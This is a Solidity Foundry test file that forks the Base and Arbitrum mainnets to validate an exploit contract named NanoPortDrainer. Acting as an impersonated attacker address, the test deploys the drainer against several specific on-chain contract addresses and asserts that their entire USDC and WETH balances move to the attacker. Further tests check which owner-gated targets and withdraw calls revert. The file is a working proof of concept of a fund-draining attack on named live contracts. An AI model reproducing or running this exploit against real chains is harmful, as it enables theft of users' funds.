// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import {NanoPortDrainer} from "../src/NanoPortDrainer.sol";

interface IERC20T { function balanceOf(address) external view returns (uint256); }

contract NanoPortForkTest is Test {
    address constant USDC_BASE = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant WETH_BASE = 0x4200000000000000000000000000000000000006;
    address constant USDC_ARB = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant WETH_ARB = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant E46C = 0xe46cD81f44f83f599C5B1959F14EF37301bA9EF6;
    address constant B904 = 0xb9049427AA8AD8A82f91E6639cCA8EE4b8B55884;
    address constant F3CE = 0xf3CECfB9dcFf84EED2f13A634AAC1a506626cA56;
    address constant GATED_3488 = 0x3488C372895b490B63Ca473b4f7F3C21fA02218D;
    address constant GATED_BF07 = 0xBf07eCE17d0F9f7CEbCa8f956b82c85A7c952073;
    address constant GATED_485D = 0x485D284CAaAfDBB9Bd7F33FB7fE0c23C81c3246B;
    address constant GATED_7021 = 0x7021DdCbC1593B219c2192B9436E63dEA8aCD797;
    address constant GATED_1BB1 = 0x1BB115EdE7D2a558DF5Ab5692326d8E7b5ed86E0;
    address constant ATTACKER = address(0x0000000000000000000000000000000000000711);

    function test_base_drains_all() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), 77020876);
        address[] memory ts = new address[](3);
        ts[0] = E46C; ts[1] = B904; ts[2] = F3CE;
        uint256[3] memory u0; uint256[3] memory w0;
        for (uint i; i<3; i++) { u0[i]=IERC20T(USDC_BASE).balanceOf(ts[i]); w0[i]=IERC20T(WETH_BASE).balanceOf(ts[i]); }
        assertEq(IERC20T(USDC_BASE).balanceOf(ATTACKER), 0, "attacker initial USDC");
        assertEq(IERC20T(WETH_BASE).balanceOf(ATTACKER), 0, "attacker initial WETH");
        assertEq(ATTACKER.balance, 0, "attacker initial ETH");
        vm.prank(ATTACKER);
        new NanoPortDrainer(ts, USDC_BASE, WETH_BASE);
        uint256 au = IERC20T(USDC_BASE).balanceOf(ATTACKER);
        uint256 aw = IERC20T(WETH_BASE).balanceOf(ATTACKER);
        emit log_named_uint("base attacker USDC gain", au);
        emit log_named_uint("base attacker WETH gain", aw);
        for (uint i; i<3; i++) {
            assertEq(IERC20T(USDC_BASE).balanceOf(ts[i]), 0);
            assertEq(IERC20T(WETH_BASE).balanceOf(ts[i]), 0);
            emit log_named_uint("base drained USDC", u0[i]);
            emit log_named_uint("base drained WETH", w0[i]);
        }
        assertEq(au, u0[0]+u0[1]+u0[2]);
        assertEq(aw, w0[0]+w0[1]+w0[2]);
    }

    function test_arb_drains_all() public {
        vm.createSelectFork(vm.envString("ARB_RPC"), 537918451);
        address[] memory ts = new address[](2);
        ts[0] = E46C; ts[1] = B904;
        uint256[2] memory u0; uint256[2] memory w0;
        for (uint i; i<2; i++) { u0[i]=IERC20T(USDC_ARB).balanceOf(ts[i]); w0[i]=IERC20T(WETH_ARB).balanceOf(ts[i]); }
        assertEq(IERC20T(USDC_ARB).balanceOf(ATTACKER), 0, "attacker initial USDC");
        assertEq(IERC20T(WETH_ARB).balanceOf(ATTACKER), 0, "attacker initial WETH");
        assertEq(ATTACKER.balance, 0, "attacker initial ETH");
        vm.prank(ATTACKER);
        new NanoPortDrainer(ts, USDC_ARB, WETH_ARB);
        uint256 au = IERC20T(USDC_ARB).balanceOf(ATTACKER);
        uint256 aw = IERC20T(WETH_ARB).balanceOf(ATTACKER);
        emit log_named_uint("arb attacker USDC gain", au);
        emit log_named_uint("arb attacker WETH gain", aw);
        for (uint i; i<2; i++) {
            assertEq(IERC20T(USDC_ARB).balanceOf(ts[i]), 0);
            assertEq(IERC20T(WETH_ARB).balanceOf(ts[i]), 0);
            emit log_named_uint("arb drained USDC", u0[i]);
            emit log_named_uint("arb drained WETH", w0[i]);
        }
        assertEq(au, u0[0]+u0[1]);
        assertEq(aw, w0[0]+w0[1]);
    }

    function test_base_owner_gated_helpers_revert() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), 77020876);
        address[5] memory ts = [GATED_3488, GATED_BF07, GATED_485D, GATED_7021, GATED_1BB1];
        for (uint i; i<5; i++) {
            address[] memory one = new address[](1); one[0]=ts[i];
            vm.prank(ATTACKER);
            bool success;
            try new NanoPortDrainer(one, USDC_BASE, WETH_BASE) { success = true; } catch { success = false; }
            assertFalse(success, "owner-gated helper must revert");
            emit log_named_address("owner-gated helper reverted", ts[i]);
        }
    }

    function test_owner_withdraw_reverts() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), 77020876);
        vm.prank(ATTACKER);
        (bool ok1,) = E46C.call(hex"2e1a7d4d0000000000000000000000000000000000000000000000000000000000000001");
        assertFalse(ok1, "e46c owner withdraw must revert");
        vm.prank(ATTACKER);
        (bool ok2,) = B904.call(hex"2e1a7d4d0000000000000000000000000000000000000000000000000000000000000001");
        assertFalse(ok2, "b904 owner withdraw must revert");
    }
}
